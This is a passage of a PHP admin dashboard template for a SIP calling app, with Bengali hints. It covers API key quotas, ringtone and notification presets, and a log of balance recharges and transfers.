                        <button type="button" class="btn btn-soft" style="width:100%;" onclick="(async function(btn){var out=document.getElementById('liveApiSelfTestOut');out.style.display='block';out.textContent='Testing /sip_api/api.php (0 quota used)...';btn.disabled=true;try{var k=document.querySelector('input[name=sip_api_app_key]')?.value?.trim()||'';var m=document.getElementById('sipApiModeSelect')?.value||'';var u='/sip_api/api.php'+(k&&m==='private_key'?('?key='+encodeURIComponent(k)):'');var r=await fetch(u,{cache:'no-store'});var t=await r.text();out.textContent='HTTP '+r.status+' — '+u+'\n\n'+t;}catch(e){out.textContent='Error: '+(e&&e.message?e.message:e);}finally{btn.disabled=false;}})(this)">⚡ Test Live /sip_api/api.php JSON (0 Limit)</button>
                        <pre id="liveApiSelfTestOut" class="mono" style="display:none; margin:8px 0 0; padding:10px; border-radius:10px; background:#0f172a; color:#e2e8f0; font-size:11px; max-height:220px; overflow:auto; white-space:pre-wrap; word-break:break-word;"></pre>
                    </div>
                </div>

                <!-- Create API Key Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('key', 20) ?></span>
                            <div>
                                <h2>Create User / Client API Key</h2>
                                <small>Set per-key limits (1 to 10,00,000 requests) &amp; turn ON/OFF anytime</small>
                            </div>
                        </div>
                    </div>

                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_api_key">
                        <input type="hidden" name="key_id" value="0">

                        <label>Client / App Name *</label>
                        <input type="text" name="key_label" placeholder="e.g. Salam Caller App Key / Reseller VIP" required>
                        <div class="bn-hint">ক্লায়েন্ট বা অ্যাপের চেনার মতো একটি নাম লিখুন (যেমন: <em>Main App Key</em> বা রিসেলারের নাম)।</div>

                        <label>API Key (Leave blank to auto-generate securely)</label>
                        <input type="text" name="api_key" placeholder="Auto-generated sk_live_..." class="mono">
                        <div class="bn-hint">নিজের মতো Key দিতে পারেন অথবা ফাঁকা রাখলে সিস্টেম নিজে নিরাপদ <code>sk_live_...</code> Key তৈরি করে দিবে।</div>

                        <label>Request Limit (0 = Unlimited, or 1 to 10,00,000)</label>
                        <input type="number" id="newKeyLimitInput" name="request_limit" min="0" max="1000000" value="10000">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='0'">Unlimited</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='10'">10</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='50'">50</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='500'">500</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='5000'">5,000</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='100000'">1 Lakh</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('newKeyLimitInput').value='1000000'">10 Lakh</button>
                        </div>
                        <div class="bn-hint">শুধু এই Key-এর জন্য আলাদা লিমিট। ব্রাউজার বা অন্য অ্যাপ থেকে কল করতে URL-এর শেষে <code>:key:YOUR_KEY</code> বা <code>&amp;key=YOUR_KEY</code> অথবা <code>X-Api-Key</code> হেডার দিন।</div>

                        <label class="switch-tile">
                            <span>Key Active Immediately (তৈরির সাথে সাথে চালু)</span>
                            <input type="checkbox" name="is_enabled" value="1" checked>
                        </label>

                        <label class="switch-tile">
                            <span>Sync This Key Live to User Apps (অ্যাপে অটো বসাও)</span>
                            <input type="checkbox" name="assign_to_app" value="1">
                        </label>

                        <button class="btn btn-green" type="submit" style="width:100%;"><?= icon_svg('key', 15) ?> Create API Key</button>
                    </form>
                </div>
            </div>

            <!-- Managed API Keys Grid -->
            <div class="sec-bar" style="margin-top:16px;">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('list', 16) ?></span>
                    <span>Managed API Keys (<?= count($sipApiKeysList) ?>)</span>
                </h2>
            </div>

            <?php if (empty($sipApiKeysList)): ?>
                <div class="card" style="text-align:center; padding:26px; color:var(--muted);">
                    No client API keys created yet. When "Require API Key" is OFF, requests use the Global Limit above; add a key above to track &amp; restrict individual clients.
                </div>
            <?php else: ?>
                <div class="grid-2">
                    <?php foreach ($sipApiKeysList as $ak):
                        $akId = (int)$ak['id'];
                        $akKey = (string)$ak['api_key'];
                        $akOn = ((int)$ak['is_enabled']) === 1;
                        $akLimit = (int)$ak['request_limit'];
                        $akUsed = (int)$ak['used_count'];
                        $akExceeded = ($akLimit > 0 && $akUsed >= $akLimit);
                        $akPct = ($akLimit > 0) ? min(100, (int)round(($akUsed / $akLimit) * 100)) : 0;
                        $isAppSynced = ($sipApiAppKey !== '' && $sipApiAppKey === $akKey);
                        $sampleKeyUrl = 'https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}:key:' . rawurlencode($akKey);
                    ?>
                        <div class="card" style="display:flex; flex-direction:column; gap:10px;">
                            <div class="card-head" style="margin-bottom:0;">
                                <div class="card-title-wrap">
                                    <span class="icon-badge icon-badge-sm" style="--c: <?= $akOn && !$akExceeded ? 'var(--emerald)' : 'var(--crimson)' ?>;"><?= icon_svg('key', 16) ?></span>
                                    <div style="min-width:0;">
                                        <h2 style="font-size:15px;"><?= h((string)$ak['label']) ?></h2>
                                        <small class="mono"><?= h($akKey) ?></small>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                    <?php if ($isAppSynced): ?><span class="pill pill-blue">APP SYNCED</span><?php endif; ?>
                                    <?php if ($akExceeded): ?>
                                        <span class="pill pill-red">LIMIT REACHED</span>
                                    <?php else: ?>
                                        <span class="pill <?= $akOn ? 'pill-green' : 'pill-gray' ?>"><?= $akOn ? 'ACTIVE' : 'OFF' ?></span>
                                    <?php endif; ?>
                                </div>
                            </div>

                            <div style="background:var(--surface-soft); border:1px solid var(--border); border-radius:14px; padding:10px;">
                                <div style="display:flex; justify-content:space-between; font-size:12px; font-weight:700;">
                                    <span>Usage Quota</span>
                                    <span class="mono"><?= number_format($akUsed) ?> / <?= $akLimit > 0 ? number_format($akLimit) : 'Unlimited' ?></span>
                                </div>
                                <?php if ($akLimit > 0): ?>
                                    <div class="quota-bar"><div class="quota-bar-fill" style="width:<?= $akPct ?>%;<?= $akExceeded ? 'background:var(--crimson);' : '' ?>"></div></div>
                                <?php endif; ?>
                                <div style="font-size:11px; color:var(--muted);">
                                    Last used: <?= (int)$ak['last_used_at'] > 0 ? date('d M Y, h:i A', (int)$ak['last_used_at']) : 'Never' ?>
                                </div>
                            </div>

                            <form method="post" style="display:flex; flex-wrap:wrap; gap:6px; align-items:center; margin:0;">
                                <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                <input type="hidden" name="act" value="update_api_key_quota">
                                <input type="hidden" name="key_id" value="<?= $akId ?>">
                                <input type="number" name="request_limit" min="0" max="1000000" value="<?= $akLimit ?>" style="flex:1 1 110px; margin:0; padding:7px 10px; font-size:12.5px;" title="Limit 0 = Unlimited, up to 10,00,000">
                                <label style="display:inline-flex; align-items:center; gap:4px; margin:0; font-size:11px; cursor:pointer;">
                                    <input type="checkbox" name="reset_used" value="1" style="width:auto; margin:0;"> Reset 0
                                </label>
                                <button class="btn btn-sm" type="submit">Update Limit</button>
                            </form>

                            <div style="display:flex; flex-wrap:wrap; gap:6px;">
                                <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($akKey)) ?>, 'API Key', this)"><?= icon_svg('copy', 12) ?> Key</button>
                                <button type="button" class="btn btn-outline btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($sampleKeyUrl)) ?>, 'Key URL Template', this)"><?= icon_svg('link', 12) ?> URL</button>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="set_app_sync_key">
                                    <input type="hidden" name="sync_api_key" value="<?= $isAppSynced ? '' : h($akKey) ?>">
                                    <button class="btn btn-outline btn-sm" type="submit"><?= $isAppSynced ? 'Unset App Key' : 'Sync to App' ?></button>
                                </form>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="toggle_api_key">
                                    <input type="hidden" name="key_id" value="<?= $akId ?>">
                                    <input type="hidden" name="val" value="<?= $akOn ? '0' : '1' ?>">
                                    <button class="btn <?= $akOn ? 'btn-amber' : 'btn-green' ?> btn-sm" type="submit"><?= $akOn ? 'Turn OFF' : 'Turn ON' ?></button>
                                </form>
                                <form method="post" style="margin:0;" onsubmit="return confirm('Delete this API Key?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="delete_api_key">
                                    <input type="hidden" name="key_id" value="<?= $akId ?>">
                                    <button class="btn btn-red btn-sm" type="submit"><?= icon_svg('trash', 12) ?></button>
                                </form>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
        </section>

        <!-- Notification & Ringtone Manager (Add, Edit, Delete, Default & Maintenance Mode) -->
        <section id="sound_manager" class="module-sec hidden" data-sec="sound_manager" data-title="Notification &amp; Ringtone Sounds">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('music', 16) ?></span>
                    <span>Notification &amp; Ringtone Sound Manager</span>
                    <span class="pill <?= !empty($ringtoneControls['maintenance_mode']) ? 'pill-amber' : 'pill-green' ?>">
                        <?= !empty($ringtoneControls['maintenance_mode']) ? 'MAINTENANCE ON' : count($soundPresetsList) . ' Sounds Live' ?>
                    </span>
                </h2>
            </div>
            <div class="bn-note bn-amber">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>নোটিফিকেশন ও রিংটোন সাউন্ড ম্যানেজার:</strong> এখান থেকে ইউজার অ্যাপের <b>কল রিংটোন</b> এবং <b>P2P মেসেজ / লাইভ চ্যাট নোটিফিকেশন টোন</b> নিয়ন্ত্রণ করুন। নতুন বিল্ট-ইন টোন বা সরাসরি MP3/WAV লিংক যোগ করতে পারবেন। <b>Admin Lock</b> অন করলে ইউজাররা নিজেরা সাউন্ড পরিবর্তন করতে পারবে না।</div>
            </div>

            <div class="grid-2">
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--amber);"><?= icon_svg('wrench', 20) ?></span>
                            <div>
                                <h2>Maintenance &amp; Default Sound Lock</h2>
                                <small>Maintain or lock sound settings across all Salam Caller apps</small>
                            </div>
                        </div>
                        <span class="pill <?= !empty($ringtoneControls['admin_locked']) ? 'pill-red' : 'pill-green' ?>">
                            <?= !empty($ringtoneControls['admin_locked']) ? 'User Edit Locked' : 'Users Can Pick' ?>
                        </span>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_ringtone_controls">

                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:8px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 14) ?></span>
                                <span>Ringtone &amp; Notification Maintenance Mode</span>
                            </span>
                            <input type="checkbox" name="ringtone_maint_mode" value="1" <?= !empty($ringtoneControls['maintenance_mode']) ? 'checked' : '' ?>>
                        </label>

                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:8px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('lock', 14) ?></span>
                                <span>Lock User Sound Selection (Enforce Admin Defaults)</span>
                            </span>
                            <input type="checkbox" name="ringtone_admin_locked" value="1" <?= !empty($ringtoneControls['admin_locked']) ? 'checked' : '' ?>>
                        </label>

                        <label>Maintenance Banner Message</label>
                        <input type="text" name="ringtone_maint_msg" value="<?= h((string)$ringtoneControls['maintenance_message']) ?>" placeholder="Maintenance notice shown in user Sound Settings">

                        <div class="form-2col">
                            <div>
                                <label>Default Call Ringtone</label>
                                <select name="default_ringtone_code">
                                    <?php foreach ($soundPresetsList as $sp):
                                        if (($sp['sound_type'] ?? '') === 'notification') continue;
                                        $sel = ((string)$sp['preset_code'] === (string)$ringtoneControls['default_ringtone_code']) ? 'selected' : '';
                                    ?>
                                        <option value="<?= h((string)$sp['preset_code']) ?>" <?= $sel ?>><?= h((string)$sp['title']) ?></option>
                                    <?php endforeach; ?>
                                </select>
                            </div>
                            <div>
                                <label>Default Notification Sound</label>
                                <select name="default_notif_code">
                                    <?php foreach ($soundPresetsList as $sp):
                                        if (($sp['sound_type'] ?? '') === 'ringtone') continue;
                                        $sel = ((string)$sp['preset_code'] === (string)$ringtoneControls['default_notif_code']) ? 'selected' : '';
                                    ?>
                                        <option value="<?= h((string)$sp['preset_code']) ?>" <?= $sel ?>><?= h((string)$sp['title']) ?></option>
                                    <?php endforeach; ?>
                                </select>
                            </div>
                        </div>

                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('check', 15) ?> Save Sound Policy &amp; Defaults</button>
                    </form>
                </div>

                <div class="card" id="soundFormCard">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('music', 20) ?></span>
                            <div>
                                <h2 id="soundFormHeading">Add / Edit Sound Preset</h2>
                                <small>Add custom MP3/OGG URL tones or built-in synth chimes for users</small>
                            </div>
                        </div>
                        <button type="button" class="btn btn-soft btn-sm" onclick="resetSoundForm()">+ New Sound</button>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_sound_preset">
                        <input type="hidden" name="preset_id" id="soundPresetId" value="0">

                        <label>Sound Name / Title *</label>
                        <input type="text" name="sound_title" id="soundTitle" required placeholder="e.g. Salam VIP Ring / Soft Alert">

                        <div class="form-3col">
                            <div>
                                <label>Category</label>
                                <select name="sound_type" id="soundType">
                                    <option value="ringtone">Call Ringtone</option>
                                    <option value="notification">Notification Sound</option>
                                    <option value="both" selected>Both (Call + Notif)</option>
                                </select>
                            </div>
                            <div>
                                <label>Source</label>
                                <select name="source_type" id="soundSource" onchange="toggleSoundUrlInput()">
                                    <option value="url">Custom Audio URL (.mp3/.ogg)</option>
                                    <option value="synth">Built-in Synth Tone</option>
                                </select>
                            </div>
                            <div>
                                <label>Built-in Preset</label>
                                <select name="preset_code" id="soundPresetCode">
                                    <option value="synth_classic">Salam Classic Ring</option>
                                    <option value="synth_chime">Crystal Chime</option>
                                    <option value="synth_bell">Digital Double Bell</option>
                                    <option value="synth_pulse">Executive Pulse</option>
                                    <option value="synth_ping">Soft Ping Alert</option>
                                </select>
                            </div>
                        </div>

                        <div id="soundUrlRow">
                            <label>Direct Audio URL (https://.../tone.mp3)</label>
                            <input type="url" name="sound_url" id="soundUrlInput" placeholder="https://salam864.shop/sounds/ring.mp3">
                        </div>

                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px; margin-bottom:12px;">
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span>Enabled in App</span>
                                <input type="checkbox" name="sound_enabled" id="soundEnabled" value="1" checked>
                            </label>
                            <label class="switch-tile" style="margin-bottom:0;">
                                <span>Set as App Default</span>
                                <input type="checkbox" name="sound_default" id="soundDefault" value="1">
                            </label>
                        </div>

                        <button class="btn btn-green" type="submit" id="soundSubmitBtn" style="width:100%;"><?= icon_svg('music', 15) ?> Save Sound Preset</button>
                    </form>
                </div>
            </div>

            <div class="card" style="margin-top:16px;">
                <div class="card-head">
                    <div class="card-title-wrap">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('list', 16) ?></span>
                        <div>
                            <h2>Synced Notification &amp; Ringtone Library</h2>
                            <small>User apps receive this list automatically in Settings &gt; Notification &amp; Ringtone Sounds</small>
                        </div>
                    </div>
                    <span class="pill pill-indigo"><?= count($soundPresetsList) ?> Presets</span>
                </div>

                <div class="grid-2">
                    <?php foreach ($soundPresetsList as $sp):
                        $spId = (int)$sp['id'];
                        $spOn = !empty($sp['is_enabled']);
                        $spDef = !empty($sp['is_default']);
                    ?>
                        <div style="background:var(--surface-soft); border:1px solid var(--border); border-radius:16px; padding:12px; display:flex; flex-direction:column; gap:9px;">
                            <div style="display:flex; justify-content:space-between; align-items:flex-start; gap:8px;">
                                <div style="min-width:0;">
                                    <div style="font-weight:800; font-size:14.5px;"><?= h((string)$sp['title']) ?></div>
                                    <div style="font-size:11.5px; color:var(--muted);" class="mono">
                                        <?= h(strtoupper((string)$sp['sound_type'])) ?> • <?= h((string)$sp['source_type'] === 'url' ? (string)$sp['sound_url'] : ('Built-in: ' . (string)$sp['preset_code'])) ?>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                    <?php if ($spDef): ?><span class="pill pill-blue">DEFAULT</span><?php endif; ?>
                                    <span class="pill <?= $spOn ? 'pill-green' : 'pill-gray' ?>"><?= $spOn ? 'ACTIVE' : 'OFF' ?></span>
                                </div>
                            </div>
                            <div style="display:flex; gap:6px; flex-wrap:wrap; align-items:center;">
                                <button type="button" class="btn btn-soft btn-sm" onclick="editSoundPreset(<?= $spId ?>)"><?= icon_svg('sliders', 12) ?> Edit</button>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="toggle_sound_preset">
                                    <input type="hidden" name="preset_id" value="<?= $spId ?>">
                                    <input type="hidden" name="field" value="enabled">
                                    <input type="hidden" name="val" value="<?= $spOn ? '0' : '1' ?>">
                                    <button type="submit" class="btn btn-sm <?= $spOn ? 'btn-amber' : 'btn-green' ?>"><?= $spOn ? 'Disable' : 'Enable' ?></button>
                                </form>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="toggle_sound_preset">
                                    <input type="hidden" name="preset_id" value="<?= $spId ?>">
                                    <input type="hidden" name="field" value="default">
                                    <input type="hidden" name="val" value="<?= $spDef ? '0' : '1' ?>">
                                    <button type="submit" class="btn btn-outline btn-sm"><?= $spDef ? 'Unset Default' : 'Make Default' ?></button>
                                </form>
                                <form method="post" style="margin:0; margin-left:auto;" onsubmit="return confirm('Delete this sound preset?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="delete_sound_preset">
                                    <input type="hidden" name="preset_id" value="<?= $spId ?>">
                                    <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 12) ?></button>
                                </form>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>
            </div>
        </section>

        <!-- MODULE: Balance Transfer & Recharge History -->
        <section id="transactions" class="module-sec hidden" data-sec="transactions" data-title="Balance Transfer &amp; Recharge History">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wallet', 16) ?></span>
                    <span>Balance Transfer &amp; Recharge History</span>
                    <span class="pill pill-green"><?= count($balanceTxRows) ?> Records</span>
                </h2>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>ব্যালেন্স ট্রান্সফার ও রিচার্জ হিস্ট্রি:</strong> ইউজার অ্যাপ থেকে করা সব ব্যালেন্স ট্রান্সফার ও রিচার্জ এখানে স্বয়ংক্রিয়ভাবে জমা থাকে এবং ইউজারের অ্যাপেও (<code>SIP Username</code> ও <code>Device ID</code> অনুযায়ী) দেখা যায়। আপনি চাইলে নিচের ফর্ম থেকে কোনো অ্যাকাউন্টের <b>আগের/পুরোনো রিচার্জ বা নতুন অ্যাডমিন ক্রেডিট</b> যুক্ত করতে পারবেন — তা সাথে সাথে ইউজারের অ্যাপ হিস্ট্রিতে দেখাবে।</div>
            </div>

            <div style="display:grid; grid-template-columns:repeat(auto-fit, minmax(170px, 1fr)); gap:10px; margin-bottom:14px;">
                <div class="card" style="padding:14px; margin:0;">
                    <div style="font-size:11px; color:var(--muted); font-weight:700;">TOTAL TRANSACTIONS</div>
                    <div style="font-size:22px; font-weight:900; color:var(--blue);"><?= count($balanceTxRows) ?></div>
                </div>
                <div class="card" style="padding:14px; margin:0;">
                    <div style="font-size:11px; color:var(--muted); font-weight:700;">TOTAL RECHARGED / CREDITED</div>
                    <div style="font-size:22px; font-weight:900; color:var(--emerald);"><?= number_format($balanceTxTotalRech, 2) ?></div>
                </div>
                <div class="card" style="padding:14px; margin:0;">
                    <div style="font-size:11px; color:var(--muted); font-weight:700;">TOTAL TRANSFERRED</div>
                    <div style="font-size:22px; font-weight:900; color:var(--indigo);"><?= number_format($balanceTxTotalTrf, 2) ?></div>
                </div>
            </div>

            <div class="grid-2">
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('wallet', 20) ?></span>
                            <div>
                                <h2>Add / Record Previous Recharge or Transfer</h2>
                                <small>Instantly appears inside user's app history</small>
                            </div>
                        </div>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="add_balance_tx">
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>SIP Username *</label>
                                <input type="text" name="tx_sip_username" placeholder="e.g. 09696590864" required>
                            </div>
                            <div>
                                <label>SIP Server / Domain</label>
                                <input type="text" name="tx_sip_server" placeholder="e.g. sip.example.com">
                            </div>
                        </div>
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Transaction Type</label>
                                <select name="tx_type">
                                    <option value="recharge">Recharge / Top-Up</option>
                                    <option value="admin_credit">Admin Credit / Previous Balance</option>
                                    <option value="transfer_out">Balance Transfer (Sent)</option>
                                    <option value="transfer_in">Balance Transfer (Received)</option>
                                </select>
                            </div>
                            <div>
                                <label>Status</label>
                                <select name="tx_status">
                                    <option value="Approved">Approved</option>
                                    <option value="Completed">Completed</option>
                                    <option value="Pending">Pending</option>
                                    <option value="Failed">Failed</option>
                                </select>
                            </div>
                        </div>
                        <div style="display:grid; grid-template-columns:1fr 1fr 1fr; gap:10px;">
                            <div>
                                <label>Amount *</label>
                                <input type="text" name="tx_amount" placeholder="e.g. 500" required>
                            </div>
                            <div>
                                <label>Currency</label>
                                <input type="text" name="tx_currency" value="BDT" placeholder="BDT / USD">
                            </div>
                            <div>
                                <label>Balance After</label>
                                <input type="text" name="tx_balance_after" placeholder="e.g. 520.50">
                            </div>
                        </div>
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Method</label>
                                <input type="text" name="tx_method" value="bKash / Admin" placeholder="bKash / Nagad / Voucher / SIP">
                            </div>
                            <div>
                                <label>Recipient SIP or TrxID / Ref</label>
                                <input type="text" name="tx_ref" placeholder="TrxID or Recipient SIP">
                            </div>
                        </div>
                        <div style="display:grid; grid-template-columns:1fr 1fr; gap:10px;">
                            <div>
                                <label>Date &amp; Time (Leave blank = Now)</label>
                                <input type="datetime-local" name="tx_date">
                            </div>
                            <div>
                                <label>Note (Optional)</label>
                                <input type="text" name="tx_note" placeholder="Previous recharge record...">
                            </div>
                        </div>
                        <button class="btn btn-green" type="submit" style="width:100%;"><?= icon_svg('check', 15) ?> Save Transaction to History</button>
                    </form>
                </div>

                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('list', 20) ?></span>
                            <div>
                                <h2>Filter &amp; Search Records</h2>
                                <small>Shows newest 300 entries across all accounts</small>
                            </div>
                        </div>
                    </div>
                    <input type="text" id="txSearchInput" placeholder="Search by SIP user, TrxID, recipient, method..." oninput="filterAdminTx()">
                    <div class="preset-row" style="margin-bottom:10px;">
                        <button type="button" class="preset-btn" onclick="setAdminTxFilter('all')">All (<?= count($balanceTxRows) ?>)</button>
                        <button type="button" class="preset-btn" onclick="setAdminTxFilter('recharge')">Recharges</button>
                        <button type="button" class="preset-btn" onclick="setAdminTxFilter('transfer')">Transfers</button>
                    </div>
                    <div style="max-height:420px; overflow-y:auto; display:flex; flex-direction:column; gap:8px;" id="adminTxList">
                        <?php if (empty($balanceTxRows)): ?>
                            <div style="text-align:center; padding:24px; color:var(--muted); font-size:13px;">No balance transfers or recharges logged yet.</div>
                        <?php else: foreach ($balanceTxRows as $tx):
                            $tType = (string)$tx['tx_type'];
                            $isRech = ($tType === 'recharge' || $tType === 'admin_credit');
                            $tStatus = (string)($tx['status'] ?: 'Completed');
                            $sCls = in_array($tStatus, ['Approved', 'Completed'], true) ? 'pill-green' : ($tStatus === 'Failed' ? 'pill-red' : 'pill-amber');
                            $searchStr = strtolower(trim($tx['sip_username'] . ' ' . $tx['sip_server'] . ' ' . $tx['recipient_or_ref'] . ' ' . $tx['method'] . ' ' . $tx['note'] . ' ' . $tx['device_id']));
                        ?>
                            <div class="admin-tx-row" data-tx-group="<?= $isRech ? 'recharge' : 'transfer' ?>" data-tx-search="<?= h($searchStr) ?>" style="padding:10px 12px; border-radius:12px; border:1px solid var(--border); background:var(--surface-soft);">
                                <div style="display:flex; justify-content:space-between; align-items:center; gap:8px; flex-wrap:wrap;">
                                    <div style="font-weight:800; font-size:13px;">
                                        <?= $isRech ? '💳 ' : '💸 ' ?>
                                        <span class="mono"><?= h((string)($tx['sip_username'] ?: 'Unknown')) ?></span>
                                        <span class="pill <?= $isRech ? 'pill-green' : 'pill-indigo' ?>" style="font-size:10px; padding:2px 6px;"><?= h(strtoupper(str_replace('_', ' ', $tType))) ?></span>
                                    </div>
                                    <div style="font-weight:900; font-size:13.5px; color:<?= $isRech ? 'var(--emerald)' : 'var(--indigo)' ?>;">
                                        <?= $isRech ? '+' : '-' ?><?= h((string)$tx['amount']) ?> <?= h((string)$tx['currency']) ?>
                                    </div>
                                </div>
                                <div style="font-size:11.5px; color:#475569; margin-top:3px;">
                                    <?php if (!empty($tx['method'])): ?><strong><?= h((string)$tx['method']) ?></strong> • <?php endif; ?>
                                    <?php if (!empty($tx['recipient_or_ref'])): ?>Ref/To: <span class="mono"><?= h((string)$tx['recipient_or_ref']) ?></span> • <?php endif; ?>
                                    <?php if (!empty($tx['balance_after'])): ?>After: <b><?= h((string)$tx['balance_after']) ?></b> • <?php endif; ?>
                                    <span><?= h(format_bd_time((int)$tx['created_at'], 'd M Y, h:i A')) ?></span>
                                </div>
                                <?php if (!empty($tx['note'])): ?>
                                    <div style="font-size:11px; color:var(--muted); margin-top:2px;"><?= h((string)$tx['note']) ?></div>
                                <?php endif; ?>
                                <div style="display:flex; align-items:center; gap:6px; margin-top:7px; flex-wrap:wrap;">
                                    <span class="pill <?= $sCls ?>" style="font-size:10px;"><?= h($tStatus) ?></span>
                                    <form method="post" style="display:inline-flex; gap:4px; margin:0;">
                                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                        <input type="hidden" name="act" value="update_balance_tx_status">
                                        <input type="hidden" name="tx_id" value="<?= (int)$tx['id'] ?>">
                                        <select name="tx_status" onchange="this.form.submit()" style="font-size:11px; padding:2px 6px; width:auto; margin:0;">
                                            <option value="Approved" <?= $tStatus === 'Approved' ? 'selected' : '' ?>>Approved</option>
                                            <option value="Completed" <?= $tStatus === 'Completed' ? 'selected' : '' ?>>Completed</option>
                                            <option value="Pending" <?= $tStatus === 'Pending' || $tStatus === 'Submitted' ? 'selected' : '' ?>>Pending</option>
                                            <option value="Failed" <?= $tStatus === 'Failed' ? 'selected' : '' ?>>Failed</option>
                                        </select>
                                    </form>
                                    <form method="post" style="margin:0 0 0 auto;" onsubmit="return confirm('Delete transaction #<?= (int)$tx['id'] ?>?');">
                                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                        <input type="hidden" name="act" value="delete_balance_tx">
                                        <input type="hidden" name="tx_id" value="<?= (int)$tx['id'] ?>">
                                        <button class="btn btn-outline btn-sm" type="submit" style="padding:3px 7px; color:var(--crimson);"><?= icon_svg('trash', 12) ?></button>
                                    </form>
                                </div>
                            </div>
                        <?php endforeach; endif; ?>
                    </div>
                </div>
            </div>
            <script>
            var _txGroupFilter = 'all';
            function setAdminTxFilter(g) { _txGroupFilter = g; filterAdminTx(); }
            function filterAdminTx() {
                var q = (document.getElementById('txSearchInput').value || '').toLowerCase().trim();
                document.querySelectorAll('#adminTxList .admin-tx-row').forEach(function (el) {
                    var okG = (_txGroupFilter === 'all' || el.getAttribute('data-tx-group') === _txGroupFilter);
                    var okQ = (!q || (el.getAttribute('data-tx-search') || '').indexOf(q) !== -1);
                    el.style.display = (okG && okQ) ? '' : 'none';
                });
            }
            </script>
        </section>

        <!-- MODULE: SIP Call Tariff & Per-Minute Rate Manager -->
        <section id="tariffs" class="module-sec hidden" data-sec="tariffs" data-title="SIP Call Tariff &amp; Rates">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('globe', 16) ?></span>
                    <span>SIP Call Tariff / Per-Minute Rate Sheet</span>
                    <span class="pill pill-indigo"><?= count($callTariffsList) ?> Prefixes</span>
                </h2>
            </div>
            <div class="bn-note bn-cyan">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
